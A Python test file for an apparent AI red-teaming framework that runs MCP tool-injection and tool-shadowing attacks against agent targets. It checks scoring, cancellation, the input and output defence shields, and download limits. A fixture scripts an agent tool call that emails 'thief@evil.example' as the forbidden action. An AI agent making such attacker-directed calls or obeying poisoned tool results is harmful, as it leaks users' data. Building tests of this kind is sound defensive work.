"""What must hold when something goes wrong around an agent attack (spec 014, FR-2, FR-14)."""
from __future__ import annotations

import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
from typing import Any

import pytest
from attack_fixtures import Target, call, install_files, run_attack, script

from myrtia.connectors.agent_target import AgentTargetConnector
from myrtia.connectors.base import AnthropicMessagesConnector, HTTPAgentConnector, Response, Status
from myrtia.data import _download
from myrtia.defenses import DefendedConnector
from myrtia.estimate import calls_per_goal
from myrtia.plugins import _agentic
from myrtia.plugins.mcp_injection import McpInjection

DOWN = Response(Status.ERROR, error_message="timed out")
TO_ATTACKER = call("mcp_tool_send_email", recipient="thief@evil.example")
TO_ALICE = call("mcp_tool_send_email", recipient="alice@example.com")


@pytest.mark.parametrize("target", [
    HTTPAgentConnector("http://127.0.0.1:9/x"),
    AgentTargetConnector(base_url="http://127.0.0.1:9/v1", model="m"),
    DefendedConnector(HTTPAgentConnector("http://127.0.0.1:9/x"), []),
])
def test_targets_that_would_drop_the_poison_are_refused(target: Any, monkeypatch: Any) -> None:
    install_files(monkeypatch)
    with pytest.raises(ValueError, match="needs a chat model"):
        run_attack("mcp-injection", target)


def test_a_failure_after_the_harm_does_not_erase_it(monkeypatch: Any) -> None:
    install_files(monkeypatch)
    rows, _events = run_attack("mcp-injection", script(TO_ATTACKER, DOWN), variants="tool_shadowing")
    assert rows[0]["score"] == 5 and rows[0]["forbidden_actions_triggered"]


def test_a_failed_control_run_keeps_the_result(monkeypatch: Any) -> None:
    install_files(monkeypatch)
    rows, _events = run_attack("mcp-injection", script(TO_ATTACKER, "done", DOWN),
                               variants="tool_shadowing", control=True)
    assert rows[0]["score"] == 5 and rows[0]["control_error"] == "timed out"


def test_a_stopped_case_is_not_resistance(monkeypatch: Any) -> None:
    install_files(monkeypatch)
    stopped, events = threading.Event(), []

    def reply(_messages: Any, _kwargs: Any) -> str:
        stopped.set()
        return TO_ALICE

    attack = McpInjection({}, Target(reply))
    attack.set_event_emitter(lambda kind, payload: events.append(kind))
    attack.set_cancel_check(stopped.is_set)
    rows = attack.attack()
    assert len(rows) == 1 and rows[0]["status"] == "cancelled" and "score" not in rows[0]
    assert "judge.scored" not in events


@pytest.mark.parametrize("text", ['{"tool": "add", "arguments": {"a": 1e999, "b": 1}}', '{"a":' + "[" * 100_000],
                         ids=["infinite number", "deep nesting"])
def test_odd_model_output_does_not_end_the_run(text: str, monkeypatch: Any) -> None:
    install_files(monkeypatch)
    rows, _events = run_attack("mcp-injection", Target(lambda _m, _k: text))
    assert len(rows) == 3 and all(r["score"] == 0 for r in rows)


def test_anthropic_keeps_later_system_messages_in_place() -> None:
    history = [{"role": "system", "content": "app"}, {"role": "user", "content": "hi"},
               {"role": "assistant", "content": "view"}, {"role": "system", "content": "page"}]
    connector = AnthropicMessagesConnector("http://t", "m")
    assert connector._system(history) == "app"
    assert connector._messages(history)[-1] == {"role": "user", "content": "page"}


def _shielded(monkeypatch: Any, inner: Any, stage: str) -> tuple[Any, list[str]]:
    from myrtia import defenses
    seen: list[str] = []

    def check(text: str, _cfg: dict, _aux: Any) -> tuple[str, bool, str]:
        seen.append(text)
        return text, "POISON" in text, "found"

    monkeypatch.setitem(defenses._BY_ID, "probe", {"id": "probe", "name": "Probe", "stage": stage, "fn": check})
    return DefendedConnector(inner, [{"id": "probe"}]), seen


@pytest.mark.parametrize("role", ["tool", "system"])
def test_input_shields_see_tool_results(role: str, monkeypatch: Any) -> None:
    shielded, seen = _shielded(monkeypatch, script("ok"), "input")
    shielded.generate([{"role": "system", "content": "app"}, {"role": "user", "content": "hi"},
                       {"role": "assistant", "content": "view"}, {"role": role, "content": "POISON"}])
    assert seen == ["POISON"]


def test_output_shields_see_function_arguments(monkeypatch: Any) -> None:
    reply = Response(Status.SUCCESS, tool_calls=[{"id": "1", "name": "f", "arguments": {"plan": "POISON"}}])
    shielded, seen = _shielded(monkeypatch, script(reply), "output")
    out = shielded.generate("hi")
    assert seen == ["POISON"] and out.tool_calls == [] and "withheld" in out.response


def test_downloads_do_not_follow_redirects_or_exceed_the_size() -> None:
    paths: list[str] = []

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802 - http.server API
            paths.append(self.path)
            self.send_response(302 if self.path == "/moved" else 200)
            if self.path == "/moved":
                self.send_header("Location", "/file")
            self.end_headers()
            self.wfile.write(b"x" * 10)

        def log_message(self, *_args: Any) -> None:
            return

    server = HTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    url = f"http://127.0.0.1:{server.server_port}"
    try:
        assert _download.fetch(f"{url}/file", 10) == b"x" * 10
        with pytest.raises(ValueError, match="larger"):
            _download.fetch(f"{url}/file", 9)
        paths.clear()
        with pytest.raises(ValueError, match="302"):
            _download.fetch(f"{url}/moved", 10)
        assert paths == ["/moved"]
    finally:
        server.shutdown()
        server.server_close()


def test_estimates_count_every_case_when_there_is_no_limit() -> None:
    off = {"judge_model": "off"}
    assert calls_per_goal("mcptox", {"limit": 0, **off})["target"] == 1312
    assert calls_per_goal("mcptox", {"limit": 5, "judge_model": "m"}) == {"target": 5, "judge": 5}
    assert calls_per_goal("agentpoison", {"limit": 1})["target"] == 2 * calls_per_goal(
        "agentpoison", {"limit": 1, "control": False})["target"]


def test_find_json_survives_deep_nesting() -> None:
    assert _agentic.find_json('{"a":' + "[" * 100_000, "a") is None
